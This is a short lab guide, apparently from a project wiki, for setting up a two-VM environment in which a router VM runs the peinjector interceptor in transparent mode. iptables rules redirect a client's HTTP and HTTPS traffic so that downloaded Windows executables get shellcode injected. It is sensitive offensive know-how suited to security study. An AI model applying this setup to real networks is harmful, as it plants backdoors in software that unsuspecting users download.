#### SETUP: 
* VM router:
  * eth0: NAT, DHCP (internet)
  * eth1: fix IP (gateway for pc1)

* VM pc1:
  * eth0


#### STEP 1 (vm router): 
install peinjector on vm "router": https://github.com/JonDoNym/peinjector/wiki/Guide:-full-installation

#### STEP 2 (vm router):
test the basic installation  (config the proxy your browser; set e shellcode; infect a pe-file)

#### STEP 3 (vm router): reconfiguration
config the transparent mode: **/etc/peinjector-interceptor/config.ini**
```
mode = transparent
```

#### STEP 4 (vm router): restart peinjector-interceptor
```
service peinjector-interceptor stop
service peinjector-interceptor start
```

#### STEP 5 (vm router): activate forwarding
```
sysctl -w net.ipv4.ip_forward=1     # this is NOT persistence !1!!11!!!
```

#### STEP 6 (vm router): redirect http and https traffic to the proxy
```
iptables -t nat -A PREROUTING -i eth1 -p tcp --dport 80 -j REDIRECT --to-port 8080   # use the "gateway for pc1" interface
iptables -t nat -A PREROUTING -i eth1 -p tcp --dport 443 -j REDIRECT --to-port 8080  # use the "gateway for pc1" interface
```

#### STEP 7 (vm router): nat for the other connections  (no http, no https)
```
iptables -t nat -A POSTROUTING -o eth0 -j MASQUERADE    # use the "internet" interface
```

#### STEP 8 (vm pc1): config the gateway
pc1 use eth1 from router as gateway!



**now it works!**